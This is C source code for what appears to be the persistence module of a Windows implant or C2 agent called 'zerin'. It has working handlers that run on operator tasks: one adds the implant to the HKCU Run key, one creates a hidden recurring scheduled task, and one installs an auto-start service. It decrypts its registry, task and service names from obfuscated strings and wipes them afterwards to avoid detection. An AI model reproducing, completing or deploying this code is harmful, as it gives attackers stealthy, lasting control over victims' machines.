#include "zerin.h"
#include "obf_strings_gen.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>

#ifdef _WIN32

int cmd_persist_runkey(const task_t *task, task_result_t *result, char *cwd) {
    HKEY hkey = NULL;
    LONG status;
    char exe_path[MAX_PATH];
    char value_name_buf[64];
    char subkey_buf[128];
    const char *value_name;
    const char *subkey;

    (void)cwd;

    // Decrypt default strings
    obf_decrypt_to(OBF_ZERIN_UPDATE, value_name_buf, sizeof(value_name_buf));
    obf_decrypt_to(OBF_RUN_KEY_PATH, subkey_buf, sizeof(subkey_buf));
    value_name = value_name_buf;
    subkey = subkey_buf;

    // Get our own executable path
    DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
    if (path_len == 0 || path_len >= MAX_PATH) {
        obf_wipe(value_name_buf, sizeof(value_name_buf));
        obf_wipe(subkey_buf, sizeof(subkey_buf));
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("Failed to get module path");
        return -1;
    }

    // Allow custom value name
    if (task->num_args >= 1 && task->args[0])
        value_name = task->args[0];

    status = RegOpenKeyExA(HKEY_CURRENT_USER, subkey, 0, KEY_WRITE, &hkey);
    if (status != ERROR_SUCCESS) {
        obf_wipe(value_name_buf, sizeof(value_name_buf));
        obf_wipe(subkey_buf, sizeof(subkey_buf));
        result->success = false;
        result->error_code = (int32_t)status;
        result->error_message = _strdup("Failed to open Run key");
        return -1;
    }

    status = RegSetValueExA(hkey, value_name, 0, REG_SZ,
                             (const BYTE *)exe_path,
                             (DWORD)(strlen(exe_path) + 1));
    RegCloseKey(hkey);

    if (status != ERROR_SUCCESS) {
        obf_wipe(value_name_buf, sizeof(value_name_buf));
        obf_wipe(subkey_buf, sizeof(subkey_buf));
        result->success = false;
        result->error_code = (int32_t)status;
        result->error_message = _strdup("Failed to set Run value");
        return -1;
    }

    char msg[512];
    snprintf(msg, sizeof(msg),
             "OK: HKCU\\%s\\%s = %s",
             subkey, value_name, exe_path);
    obf_wipe(value_name_buf, sizeof(value_name_buf));
    obf_wipe(subkey_buf, sizeof(subkey_buf));
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

int cmd_persist_schtask(const task_t *task, task_result_t *result, char *cwd) {
    char exe_path[MAX_PATH];
    char cmd_line[1024];
    char task_name_buf[64];
    const char *task_name;
    const char *interval_min = "60";

    obf_decrypt_to(OBF_ZERIN_MAINTENANCE, task_name_buf, sizeof(task_name_buf));
    task_name = task_name_buf;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;

    (void)cwd;

    {
        DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
        if (path_len == 0 || path_len >= MAX_PATH) {
            obf_wipe(task_name_buf, sizeof(task_name_buf));
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to get module path");
            return -1;
        }
    }

    if (task->num_args >= 1 && task->args[0])
        task_name = task->args[0];
    if (task->num_args >= 2 && task->args[1])
        interval_min = task->args[1];

    /* Validate interval_min is purely numeric (prevent command injection) */
    {
        const char *p = interval_min;
        while (*p) {
            if (*p < '0' || *p > '9') {
                obf_wipe(task_name_buf, sizeof(task_name_buf));
                result->success = false;
                result->error_code = -1;
                result->error_message = _strdup("Invalid interval: must be numeric");
                return -1;
            }
            p++;
        }
    }

    /* Validate task_name contains no shell metacharacters */
    {
        const char *p = task_name;
        while (*p) {
            if (*p == '&' || *p == '|' || *p == '>' || *p == '<' ||
                *p == '^' || *p == '%' || *p == '!' || *p == '`' ||
                *p == '\n' || *p == '\r') {
                obf_wipe(task_name_buf, sizeof(task_name_buf));
                result->success = false;
                result->error_code = -1;
                result->error_message = _strdup("Invalid task name: contains shell metacharacters");
                return -1;
            }
            p++;
        }
    }

    {
        char schtasks_fmt[256];
        obf_decrypt_to(OBF_SCHTASKS_FMT, schtasks_fmt, sizeof(schtasks_fmt));
        snprintf(cmd_line, sizeof(cmd_line), schtasks_fmt,
                 task_name, exe_path, interval_min);
        obf_wipe(schtasks_fmt, sizeof(schtasks_fmt));
    }

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    memset(&pi, 0, sizeof(pi));

    if (!CreateProcessA(NULL, cmd_line, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        obf_wipe(task_name_buf, sizeof(task_name_buf));
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("ERR 101: process create");
        return -1;
    }

    WaitForSingleObject(pi.hProcess, 15000);

    DWORD exit_code = 1;
    GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    if (exit_code != 0) {
        obf_wipe(task_name_buf, sizeof(task_name_buf));
        result->success = false;
        result->error_code = (int32_t)exit_code;
        result->error_message = _strdup("ERR 102: non-zero exit code");
        return -1;
    }

    char msg[512];
    snprintf(msg, sizeof(msg),
             "Scheduled task '%s' created (every %s minutes): %s",
             task_name, interval_min, exe_path);
    obf_wipe(task_name_buf, sizeof(task_name_buf));
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

int cmd_persist_service(const task_t *task, task_result_t *result, char *cwd) {
    char exe_path[MAX_PATH];
    char svc_name_buf[64];
    char display_name_buf[64];
    const char *svc_name;
    const char *display_name;
    SC_HANDLE sc_manager = NULL;
    SC_HANDLE sc_service = NULL;

    (void)cwd;

    obf_decrypt_to(OBF_ZERIN_SVC, svc_name_buf, sizeof(svc_name_buf));
    obf_decrypt_to(OBF_ZERIN_DISPLAY, display_name_buf, sizeof(display_name_buf));
    svc_name = svc_name_buf;
    display_name = display_name_buf;

    {
        DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
        if (path_len == 0 || path_len >= MAX_PATH) {
            obf_wipe(svc_name_buf, sizeof(svc_name_buf));
            obf_wipe(display_name_buf, sizeof(display_name_buf));
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to get module path");
            return -1;
        }
    }

    if (task->num_args >= 1 && task->args[0])
        svc_name = task->args[0];
    if (task->num_args >= 2 && task->args[1])
        display_name = task->args[1];

    sc_manager = OpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!sc_manager) {
        obf_wipe(svc_name_buf, sizeof(svc_name_buf));
        obf_wipe(display_name_buf, sizeof(display_name_buf));
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("Failed to open SCM (need elevation)");
        return -1;
    }

    sc_service = CreateServiceA(
        sc_manager,
        svc_name,
        display_name,
        SERVICE_ALL_ACCESS,
        SERVICE_WIN32_OWN_PROCESS,
        SERVICE_AUTO_START,
        SERVICE_ERROR_IGNORE,
        exe_path,
        NULL, NULL, NULL, NULL, NULL
    );

    if (!sc_service) {
        DWORD err = GetLastError();
        CloseServiceHandle(sc_manager);
        obf_wipe(svc_name_buf, sizeof(svc_name_buf));
        obf_wipe(display_name_buf, sizeof(display_name_buf));
        result->success = false;
        result->error_code = (int32_t)err;
        if (err == ERROR_SERVICE_EXISTS)
            result->error_message = _strdup("Service already exists");
        else
            result->error_message = _strdup("Failed to create service");
        return -1;
    }

    CloseServiceHandle(sc_service);
    CloseServiceHandle(sc_manager);

    char msg[512];
    snprintf(msg, sizeof(msg),
             "Service '%s' (%s) created with AUTO_START: %s",
             svc_name, display_name, exe_path);
    obf_wipe(svc_name_buf, sizeof(svc_name_buf));
    obf_wipe(display_name_buf, sizeof(display_name_buf));
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

#endif // _WIN32
